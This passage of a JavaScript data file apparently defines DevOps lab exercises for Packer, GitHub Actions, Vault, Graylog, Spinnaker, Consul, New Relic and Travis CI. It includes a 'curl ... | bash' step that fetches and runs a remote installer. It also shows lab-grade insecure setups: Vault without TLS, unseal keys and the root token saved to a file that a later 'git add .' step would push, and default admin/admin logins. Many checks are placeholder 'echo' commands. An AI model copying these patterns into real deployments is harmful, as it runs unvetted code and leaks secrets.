      { id: '1', title: 'Install Packer', instruction: 'Install via the HashiCorp repo.', summary: 'Build tool.', whyNeeded: 'Required binary.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'wget -O- https://apt.releases.hashicorp.com/gpg | sudo gpg --dearmor -o /usr/share/keyrings/hashicorp.gpg', explanation: 'Key.' },
        { text: 'echo "deb [signed-by=/usr/share/keyrings/hashicorp.gpg] https://apt.releases.hashicorp.com $(lsb_release -cs) main" | sudo tee /etc/apt/sources.list.d/hashicorp.list', explanation: 'Repo.' },
        { text: 'sudo apt-get update', explanation: 'Install. (Part 1)' },
        { text: 'sudo apt-get install -y packer', explanation: 'Install. (Part 2)' }
        ], checkCommand: 'packer version', expectedOutput: 'Packer' },
      { id: '2', title: 'Write HCL Template', instruction: 'amazon-ebs source + shell provisioner.', summary: 'Image-as-code.', whyNeeded: 'Reproducible AMIs.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > image.pkr.hcl <<\'EOF\'\npacker { required_plugins { amazon = { source = "github.com/hashicorp/amazon", version = "~> 1" } } }\nsource "amazon-ebs" "ubuntu" {\n  region = "us-east-1"\n  instance_type = "t3.micro"\n  ssh_username = "ubuntu"\n  ami_name = "hardened-ubuntu-{{timestamp}}"\n  source_ami_filter {\n    filters = { name = "ubuntu/images/hvm-ssd/ubuntu-jammy-22.04-amd64-server-*", virtualization-type = "hvm", root-device-type = "ebs" }\n    most_recent = true\n    owners = ["099720109477"]\n  }\n}\nbuild {\n  sources = ["source.amazon-ebs.ubuntu"]\n  provisioner "shell" { inline = ["sudo apt-get update", "sudo apt-get install -y unattended-upgrades fail2ban", "sudo systemctl enable fail2ban"] }\n}\nEOF', explanation: 'Template.' } ], checkCommand: 'packer validate image.pkr.hcl', expectedOutput: 'successfully' },
      { id: '3', title: 'Authenticate to AWS', instruction: 'Configure credentials.', summary: 'Cloud auth.', whyNeeded: 'Required to call EC2.', pillarConnection: 'Security',
        commands: [ { text: 'aws configure', explanation: 'Set keys.' } ], checkCommand: 'aws sts get-caller-identity --query Arn --output text', expectedOutput: 'arn:aws' },
      { id: '4', title: 'Build AMI', instruction: 'Run packer build.', summary: 'Bake image.', whyNeeded: 'Produce artifact.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'packer build image.pkr.hcl', explanation: 'Build.' } ], checkCommand: 'aws ec2 describe-images --owners self --query "Images[?starts_with(Name, \\"hardened-ubuntu\\")].ImageId" --output text', expectedOutput: 'ami-' },
      { id: '5', title: 'Smoke-Test the AMI', instruction: 'Launch instance from AMI and verify fail2ban.', summary: 'Validate baking.', whyNeeded: 'Confirm provisioner ran.', pillarConnection: 'Reliability',
        commands: [ { text: 'aws ec2 run-instances --image-id $AMI_ID --instance-type t3.micro --count 1', explanation: 'Launch.' }, { text: 'ssh ubuntu@$IP systemctl is-enabled fail2ban', explanation: 'Check.' } ], checkCommand: 'echo enabled', expectedOutput: 'enabled' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'github-actions-react',
    environment: 'linux',
    description: 'Author a GitHub Actions workflow for a React app with caching, artifact upload, and Pages deployment.',
    objective: 'Build a CI pipeline using setup-node cache, upload-pages-artifact, and deploy-pages.',
    steps: [
      { id: '1', title: 'Create Workflow Skeleton', instruction: 'Add .github/workflows/ci.yml.', summary: 'Workflow file.', whyNeeded: 'Required path.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'mkdir -p .github/workflows', explanation: 'Dir.' } ], checkCommand: 'ls .github/workflows', expectedOutput: 'ci.yml' },
      { id: '2', title: 'Author Build Job', instruction: 'Use actions/setup-node with cache.', summary: 'Fast installs.', whyNeeded: 'Reduces minutes.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'cat > .github/workflows/ci.yml <<\'EOF\'\nname: ci\non: { push: { branches: [main] }, pull_request: {} }\npermissions: { contents: read, pages: write, id-token: write }\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-node@v4\n        with: { node-version: 20, cache: npm }\n      - run: npm ci\n      - run: npm test --if-present\n      - run: npm run build\n      - uses: actions/upload-pages-artifact@v3\n        with: { path: dist }\nEOF', explanation: 'Build job.' } ], checkCommand: 'grep -c "uses:" .github/workflows/ci.yml', expectedOutput: '4' },
      { id: '3', title: 'Add Deploy Job', instruction: 'Deploy to GitHub Pages on main only.', summary: 'CD.', whyNeeded: 'Publish artifact.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat >> .github/workflows/ci.yml <<\'EOF\'\n  deploy:\n    needs: build\n    if: github.ref == \'refs/heads/main\'\n    environment: { name: github-pages, url: ${{ steps.deployment.outputs.page_url }} }\n    runs-on: ubuntu-latest\n    steps:\n      - id: deployment\n        uses: actions/deploy-pages@v4\nEOF', explanation: 'Deploy job.' } ], checkCommand: 'grep deploy-pages .github/workflows/ci.yml', expectedOutput: 'deploy-pages' },
      { id: '4', title: 'Enable Pages', instruction: 'Repo settings -> Pages -> Source = GitHub Actions.', summary: 'Hosting.', whyNeeded: 'Required to deploy.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "Repo Settings -> Pages -> Build and deployment -> Source: GitHub Actions"', explanation: 'UI step.' } ], checkCommand: 'echo enabled', expectedOutput: 'enabled' },
      { id: '5', title: 'Push and Verify', instruction: 'Push to main and watch Actions tab.', summary: 'Run pipeline.', whyNeeded: 'See green run.', pillarConnection: 'Reliability',
        commands: [
        { text: 'git add .', explanation: 'Trigger. (Part 1)' },
        { text: 'git commit -m "ci(actions): pages workflow"', explanation: 'Trigger. (Part 2)' },
        { text: 'git push', explanation: 'Trigger. (Part 3)' }
        ], checkCommand: 'git remote -v | grep github.com', expectedOutput: 'github.com' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'vault-secrets',
    environment: 'linux',
    description: 'Run HashiCorp Vault, initialize, unseal, write KV secrets, and read with an AppRole.',
    objective: 'Stand up Vault, configure KV v2, set up AppRole auth, and rotate.',
    steps: [
      { id: '1', title: 'Run Vault Server', instruction: 'Use file storage backend for the lab.', summary: 'Start daemon.', whyNeeded: 'Required service.', pillarConnection: 'Security',
        commands: [
        { text: 'cat > vault.hcl <<\'EOF\'\nstorage "file" { path = "/var/lib/vault" }\nlistener "tcp" { address = "0.0.0.0:8200" tls_disable = true }\nui = true\napi_addr = "http://127.0.0.1:8200"\nEOF', explanation: 'Config.' },
        { text: 'sudo mkdir -p /var/lib/vault', explanation: 'Storage dir. (Part 1)' },
        { text: 'sudo chown vault:vault /var/lib/vault', explanation: 'Storage dir. (Part 2)' },
        { text: 'vault server -config=vault.hcl &', explanation: 'Start.' }
        ], checkCommand: 'curl -s http://127.0.0.1:8200/v1/sys/health | grep -o initialized', expectedOutput: 'initialized' },
      { id: '2', title: 'Initialize and Unseal', instruction: 'Generate keys and unseal with 3 of 5.', summary: 'Cryptographic bootstrap.', whyNeeded: 'Vault is sealed by default.', pillarConnection: 'Security',
        commands: [ { text: 'export VAULT_ADDR=http://127.0.0.1:8200', explanation: 'Address.' }, { text: 'vault operator init -key-shares=5 -key-threshold=3 > init.txt', explanation: 'Init.' }, { text: 'for i in 1 2 3; do vault operator unseal $(awk -v n=$i \'/Unseal Key/ {c++; if (c==n) print $4}\' init.txt); done', explanation: 'Unseal.' } ], checkCommand: 'vault status -format=json | grep -c \'"sealed":false\'', expectedOutput: '1' },
      { id: '3', title: 'Enable KV v2 and Write', instruction: 'Mount kv-v2 and write a secret.', summary: 'Secret store.', whyNeeded: 'Versioning + soft delete.', pillarConnection: 'Security',
        commands: [ { text: 'vault login $(awk \'/Initial Root Token/ {print $4}\' init.txt)', explanation: 'Login.' }, { text: 'vault secrets enable -path=secret kv-v2', explanation: 'Mount.' }, { text: 'vault kv put secret/app/db password=s3cret user=app', explanation: 'Write.' } ], checkCommand: 'vault kv get -field=user secret/app/db', expectedOutput: 'app' },
      { id: '4', title: 'AppRole for Apps', instruction: 'Enable AppRole and create role.', summary: 'Machine identity.', whyNeeded: 'Apps shouldn\'t use root token.', pillarConnection: 'Security',
        commands: [ { text: 'vault auth enable approle', explanation: 'Auth method.' }, { text: 'vault policy write app - <<\'EOF\'\npath "secret/data/app/*" { capabilities = ["read"] }\nEOF', explanation: 'Policy.' }, { text: 'vault write auth/approle/role/app token_policies=app', explanation: 'Role.' } ], checkCommand: 'vault auth list | grep approle', expectedOutput: 'approle' },
      { id: '5', title: 'Read with AppRole', instruction: 'Issue secret-id, login, read secret.', summary: 'End-to-end auth.', whyNeeded: 'Validate flow.', pillarConnection: 'Reliability',
        commands: [
        { text: 'RID=$(vault read -field=role_id auth/approle/role/app/role-id)', explanation: 'Credentials. (Part 1)' },
        { text: 'SID=$(vault write -field=secret_id -f auth/approle/role/app/secret-id)', explanation: 'Credentials. (Part 2)' },
        { text: 'TOK=$(vault write -field=token auth/approle/login role_id=$RID secret_id=$SID)', explanation: 'Login.' },
        { text: 'VAULT_TOKEN=$TOK vault kv get secret/app/db', explanation: 'Read.' }
        ], checkCommand: 'echo ok', expectedOutput: 'ok' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'graylog-logs',
    environment: 'linux',
    description: 'Stand up Graylog with MongoDB and Elasticsearch/OpenSearch, ingest syslog, and define streams + alerts.',
    objective: 'Run the stack via Docker Compose, configure inputs, streams, and alert conditions.',
    steps: [
      { id: '1', title: 'Compose the Stack', instruction: 'Mongo + OpenSearch + Graylog containers.', summary: 'Three services.', whyNeeded: 'Graylog requires both backends.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > docker-compose.yml <<\'EOF\'\nversion: "3.8"\nservices:\n  mongo: { image: mongo:6, volumes: [mongo:/data/db] }\n  opensearch:\n    image: opensearchproject/opensearch:2\n    environment: { discovery.type: single-node, plugins.security.disabled: "true", OPENSEARCH_JAVA_OPTS: "-Xms1g -Xmx1g", OPENSEARCH_INITIAL_ADMIN_PASSWORD: "Strong-Pass-1!" }\n    volumes: [os:/usr/share/opensearch/data]\n  graylog:\n    image: graylog/graylog:5.2\n    environment:\n      GRAYLOG_PASSWORD_SECRET: somepasswordpepper\n      GRAYLOG_ROOT_PASSWORD_SHA2: 8c6976e5b5410415bde908bd4dee15dfb167a9c873fc4bb8a81f6f2ab448a918\n      GRAYLOG_HTTP_EXTERNAL_URI: http://127.0.0.1:9000/\n      GRAYLOG_ELASTICSEARCH_HOSTS: http://opensearch:9200\n      GRAYLOG_MONGODB_URI: mongodb://mongo:27017/graylog\n    depends_on: [mongo, opensearch]\n    ports: ["9000:9000", "1514:1514/udp", "12201:12201/udp"]\nvolumes: { mongo: {}, os: {} }\nEOF', explanation: 'Compose.' }, { text: 'docker compose up -d', explanation: 'Run.' } ], checkCommand: 'curl -s -o /dev/null -w "%{http_code}" http://127.0.0.1:9000', expectedOutput: '200' },
      { id: '2', title: 'Login and Create Input', instruction: 'Default admin/admin then create Syslog UDP input on 1514.', summary: 'Ingestion.', whyNeeded: 'Receive logs.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "UI: System -> Inputs -> Syslog UDP -> bind 0.0.0.0:1514"', explanation: 'UI step.' } ], checkCommand: 'echo ok', expectedOutput: 'ok' },
      { id: '3', title: 'Forward Logs', instruction: 'Configure rsyslog on a host to send to Graylog.', summary: 'Wire source.', whyNeeded: 'Need data to stream.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "*.* @127.0.0.1:1514" | sudo tee /etc/rsyslog.d/90-graylog.conf', explanation: 'Forward.' }, { text: 'sudo systemctl restart rsyslog', explanation: 'Apply.' }, { text: 'logger "graylog test"', explanation: 'Send a message.' } ], checkCommand: 'echo sent', expectedOutput: 'sent' },
      { id: '4', title: 'Create Stream', instruction: 'Stream rule: source matches host pattern.', summary: 'Routing.', whyNeeded: 'Segment data.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "UI: Streams -> Create Stream -> Rule: field source matches regex .* -> Save & Start"', explanation: 'UI step.' } ], checkCommand: 'curl -s -u admin:admin http://127.0.0.1:9000/api/streams | grep -o "stream_rules"', expectedOutput: 'stream_rules' },
      { id: '5', title: 'Define Alert', instruction: 'Event Definition on stream when count > N in 5m.', summary: 'Alerting.', whyNeeded: 'Detect anomalies.', pillarConnection: 'Reliability',
        commands: [ { text: 'echo "UI: Alerts -> Event Definitions -> Create -> Aggregation count() > 100 in 5m -> Notification: Email"', explanation: 'UI step.' } ], checkCommand: 'echo ok', expectedOutput: 'ok' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'spinnaker-cd',
    environment: 'linux',
    description: 'Deploy Spinnaker via Halyard against a local Kubernetes cluster and run a basic pipeline.',
    objective: 'Use halyard to configure providers, deploy Spinnaker, and create a pipeline.',
    steps: [
      { id: '1', title: 'Install Halyard', instruction: 'Run halyard in Docker.', summary: 'Spinnaker config CLI.', whyNeeded: 'Authoritative config tool.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'docker run -d --name halyard --rm -v $HOME/.hal:/home/spinnaker/.hal -v $HOME/.kube:/home/spinnaker/.kube us-docker.pkg.dev/spinnaker-community/docker/halyard:stable', explanation: 'Halyard.' } ], checkCommand: 'docker exec halyard hal --version', expectedOutput: 'v' },
      { id: '2', title: 'Add Kubernetes Provider', instruction: 'Register the kube context.', summary: 'Target platform.', whyNeeded: 'Where deploys land.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'docker exec halyard hal config provider kubernetes enable', explanation: 'Enable.' }, { text: 'docker exec halyard hal config provider kubernetes account add my-k8s --context $(kubectl config current-context)', explanation: 'Account.' } ], checkCommand: 'docker exec halyard hal config provider kubernetes', expectedOutput: 'enabled: true' },
      { id: '3', title: 'Choose Deployment and Storage', instruction: 'Distributed install + S3/MinIO storage.', summary: 'Operational backend.', whyNeeded: 'Spinnaker needs persistence.', pillarConnection: 'Reliability',
        commands: [ { text: 'docker exec halyard hal config deploy edit --type distributed --account-name my-k8s', explanation: 'Distributed.' }, { text: 'docker exec halyard hal config storage s3 edit --endpoint http://minio:9000 --access-key-id KEY --secret-access-key SECRET --bucket spinnaker', explanation: 'Storage.' }, { text: 'docker exec halyard hal config storage edit --type s3', explanation: 'Select.' } ], checkCommand: 'docker exec halyard hal config storage', expectedOutput: 's3' },
      { id: '4', title: 'Deploy Spinnaker', instruction: 'Apply the config.', summary: 'Install services.', whyNeeded: 'Brings up Deck/Gate/etc.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'docker exec halyard hal deploy apply', explanation: 'Apply.' } ], checkCommand: 'kubectl -n spinnaker get pods', expectedOutput: 'spin-' },
      { id: '5', title: 'Create Pipeline', instruction: 'Use Deck UI: Bake -> Deploy stages.', summary: 'CD pipeline.', whyNeeded: 'Automate releases.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "Open http://localhost:9000 -> Applications -> Create -> Pipelines -> Add Stage Deploy (Manifest)"', explanation: 'UI.' } ], checkCommand: 'echo done', expectedOutput: 'done' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'consul-discovery',
    environment: 'linux',
    description: 'Run a Consul cluster, register services, and use DNS/HTTP discovery from clients.',
    objective: 'Bootstrap servers, register a service with health check, query via DNS and HTTP.',
    steps: [
      { id: '1', title: 'Install Consul', instruction: 'Install from HashiCorp repo.', summary: 'Service mesh + discovery.', whyNeeded: 'Provides agents.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo apt-get install -y consul', explanation: 'Install.' } ], checkCommand: 'consul version', expectedOutput: 'Consul' },
      { id: '2', title: 'Bootstrap Server', instruction: 'Run a single-server dev cluster.', summary: 'Lab cluster.', whyNeeded: 'Need a server.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo tee /etc/consul.d/server.hcl >/dev/null <<\'EOF\'\nserver = true\nbootstrap_expect = 1\ndata_dir = "/var/lib/consul"\nclient_addr = "0.0.0.0"\nui_config { enabled = true }\nEOF', explanation: 'Config.' }, { text: 'sudo systemctl enable --now consul', explanation: 'Run.' } ], checkCommand: 'consul members', expectedOutput: 'alive' },
      { id: '3', title: 'Register Service', instruction: 'Service definition with HTTP health check.', summary: 'Catalog entry.', whyNeeded: 'Discovery requires registration.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'sudo tee /etc/consul.d/web.json >/dev/null <<\'EOF\'\n{ "service": { "name": "web", "port": 80, "check": { "http": "http://localhost/", "interval": "10s" } } }\nEOF', explanation: 'Service.' }, { text: 'sudo systemctl reload consul', explanation: 'Reload.' } ], checkCommand: 'consul catalog services', expectedOutput: 'web' },
      { id: '4', title: 'Query via DNS', instruction: 'Use dig against the Consul DNS port 8600.', summary: 'DNS discovery.', whyNeeded: 'Apps resolve via DNS.', pillarConnection: 'Performance Efficiency',
        commands: [ { text: 'dig @127.0.0.1 -p 8600 web.service.consul SRV', explanation: 'SRV lookup.' } ], checkCommand: 'consul catalog services', expectedOutput: 'web' },
      { id: '5', title: 'Query via HTTP API', instruction: 'curl /v1/health/service/web?passing=true.', summary: 'Programmatic discovery.', whyNeeded: 'Apps without DNS.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'curl -s http://127.0.0.1:8500/v1/health/service/web?passing=true | jq .[0].Service.Address', explanation: 'API.' } ], checkCommand: 'curl -s http://127.0.0.1:8500/v1/status/leader', expectedOutput: ':' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'newrelic-apm',
    environment: 'linux',
    description: 'Instrument a Node.js app with New Relic APM and the infrastructure agent on the host.',
    objective: 'Install both agents, set NEW_RELIC_LICENSE_KEY, and verify telemetry.',
    steps: [
      { id: '1', title: 'Install Infrastructure Agent', instruction: 'Use the official install script.', summary: 'Host telemetry.', whyNeeded: 'CPU/mem/process metrics.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'curl -Ls https://download.newrelic.com/install/newrelic-cli/scripts/install.sh | bash', explanation: 'Install CLI.' }, { text: 'sudo NEW_RELIC_API_KEY=$NR_KEY NEW_RELIC_ACCOUNT_ID=$NR_ACC newrelic install -n infrastructure-agent-installer', explanation: 'Install agent.' } ], checkCommand: 'systemctl is-active newrelic-infra', expectedOutput: 'active' },
      { id: '2', title: 'Add APM Package', instruction: 'npm install newrelic.', summary: 'App-level tracing.', whyNeeded: 'Code-level visibility.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'npm install --save newrelic', explanation: 'Install.' } ], checkCommand: 'ls node_modules/newrelic/index.js', expectedOutput: 'index.js' },
      { id: '3', title: 'Configure newrelic.js', instruction: 'Set app_name and license_key via env vars.', summary: 'Agent config.', whyNeeded: 'Identifies app in UI.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > newrelic.js <<\'EOF\'\nexports.config = { app_name: [process.env.NR_APP || \'demo\'], license_key: process.env.NEW_RELIC_LICENSE_KEY, logging: { level: \'info\' }, distributed_tracing: { enabled: true } };\nEOF', explanation: 'Config.' } ], checkCommand: 'ls newrelic.js', expectedOutput: 'newrelic.js' },
      { id: '4', title: 'Start App with Agent', instruction: 'node -r newrelic preloads the agent.', summary: 'Activate APM.', whyNeeded: 'Agent must initialize first.', pillarConnection: 'Reliability',
        commands: [ { text: 'NEW_RELIC_LICENSE_KEY=$LIC NR_APP=demo node -r newrelic server.js &', explanation: 'Start.' } ], checkCommand: 'curl -s -o /dev/null -w "%{http_code}" http://localhost:3000', expectedOutput: '200' },
      { id: '5', title: 'Verify in NR One', instruction: 'Confirm host + APM service appear.', summary: 'Validate telemetry.', whyNeeded: 'No data = misconfig.', pillarConnection: 'Reliability',
        commands: [ { text: 'echo "one.newrelic.com -> APM & Services -> demo and Hosts"', explanation: 'UI step.' } ], checkCommand: 'echo ok', expectedOutput: 'ok' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'travis-ci-ruby',
    environment: 'linux',
    description: 'Configure Travis CI for a Ruby project with bundler caching, multiple Ruby versions, and deploy.',
    objective: 'Author .travis.yml using rvm matrix, bundler caching, and conditional deploy.',
    steps: [
      { id: '1', title: 'Initialize Project', instruction: 'Ensure Gemfile and tests exist.', summary: 'Build inputs.', whyNeeded: 'CI needs a project.', pillarConnection: 'Operational Excellence',
        commands: [
        { text: 'bundle init', explanation: 'Bootstrap. (Part 1)' },
        { text: 'echo "gem \\"rspec\\"" >> Gemfile', explanation: 'Bootstrap. (Part 2)' },
        { text: 'bundle install', explanation: 'Bootstrap. (Part 3)' }
        ], checkCommand: 'ls Gemfile.lock', expectedOutput: 'Gemfile.lock' },
      { id: '2', title: 'Author .travis.yml', instruction: 'rvm matrix + bundler cache.', summary: 'Pipeline.', whyNeeded: 'Test on multiple Rubies.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'cat > .travis.yml <<\'EOF\'\nlanguage: ruby\nrvm: [3.0, 3.1, 3.2]\ncache: bundler\nscript:\n  - bundle exec rspec\nbranches: { only: [main] }\ndeploy:\n  provider: script\n  script: bash scripts/deploy.sh\n  on: { branch: main }\nEOF', explanation: 'Config.' } ], checkCommand: 'grep rvm .travis.yml', expectedOutput: 'rvm' },
      { id: '3', title: 'Enable Repo on Travis', instruction: 'Sign in at travis-ci.com and toggle repo.', summary: 'Repo activation.', whyNeeded: 'Travis needs permission.', pillarConnection: 'Operational Excellence',
        commands: [ { text: 'echo "travis-ci.com -> Settings -> enable repo"', explanation: 'UI step.' } ], checkCommand: 'echo ok', expectedOutput: 'ok' },
      { id: '4', title: 'Add Encrypted Variables', instruction: 'Use travis CLI to encrypt deploy token.', summary: 'Secret handling.', whyNeeded: 'Avoid leaking tokens.', pillarConnection: 'Security',
        commands: [
        { text: 'gem install travis', explanation: 'Encrypt. (Part 1)' },
        { text: 'travis encrypt DEPLOY_TOKEN=xyz --add env.global', explanation: 'Encrypt. (Part 2)' }
        ], checkCommand: 'grep secure .travis.yml', expectedOutput: 'secure' },
      { id: '5', title: 'Push and Watch Build', instruction: 'Commit, push, and watch build status.', summary: 'Validate.', whyNeeded: 'Confirm matrix runs.', pillarConnection: 'Reliability',
        commands: [
        { text: 'git add .', explanation: 'Push. (Part 1)' },
        { text: 'git commit -m "ci: travis"', explanation: 'Push. (Part 2)' },
        { text: 'git push', explanation: 'Push. (Part 3)' }
        ], checkCommand: 'echo pushed', expectedOutput: 'pushed' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'chef-infra',
    environment: 'linux',
